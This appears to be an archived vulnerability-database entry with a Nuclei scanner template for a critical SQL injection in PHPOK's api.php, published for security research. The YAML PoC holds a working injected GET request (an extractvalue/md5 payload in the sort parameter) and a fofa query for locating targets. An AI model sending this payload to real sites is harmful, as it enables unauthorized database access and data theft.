---
title: 'phpok-sqli: PHPOK - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: phpok
product: phpok
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpok-sqli.yaml
biupoc_url: https://poc.biu.life/ti/4iViKL50RHw7xyySKwLoHletvOm4cqoVP4TTXyIeIWJiklfJGOLv_aGxiTaoXRUMQXhkCVbZnVTb
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpok-sqli.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/phpok_sqli/
- https://s4e.io/tools/phpok-sql-injection
- https://github.com/qinggan/phpok/issues/15
- https://cve.imfht.com/product/PHPOK?lang=en
- https://github.com/qinggan/phpok/issues/8
- https://cve.imfht.com/detail/CVE-2023-29881?lang=en
---

# phpok-sqli: PHPOK - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4iViKL50RHw7xyySKwLoHletvOm4cqoVP4TTXyIeIWJiklfJGOLv_aGxiTaoXRUMQXhkCVbZnVTb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpok
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PHPOK contains a SQL injection vulnerability via a GET request. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: phpok-sqli

info:
  name: PHPOK - SQL Injection
  author: ritikchaddha
  severity: critical
  description: PHPOK contains a SQL injection vulnerability via a GET request. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://cve.report/software/phpok/phpok
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
    cpe: cpe:2.3:a:phpok:phpok:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="phpok"
    product: phpok
    vendor: phpok
  tags: phpok,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - '{{BaseURL}}/api.php?c=project&f=index&token=1234&id=news&sort=1 and extractvalue(1,concat(0x7e,md5({{num}}))) --+'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5({{num}})}}'
# digest: 490a0046304402202fe049e040aca6052a9e86eea0c2bf4502f494eed86b9ad974754c6077bbf6e9022005a1f2a94f23c7314643f0c1a24ad0784ff7dfdce9299f85bf888c0c9d4c8da0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_phpok-sqli-phpok-sql-injection.yaml`](../../pocs/2025/2025_phpok-sqli-phpok-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpok-sqli.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/phpok_sqli/
- https://s4e.io/tools/phpok-sql-injection
- https://github.com/qinggan/phpok/issues/15
- https://cve.imfht.com/product/PHPOK?lang=en
- https://github.com/qinggan/phpok/issues/8
- https://cve.imfht.com/detail/CVE-2023-29881?lang=en
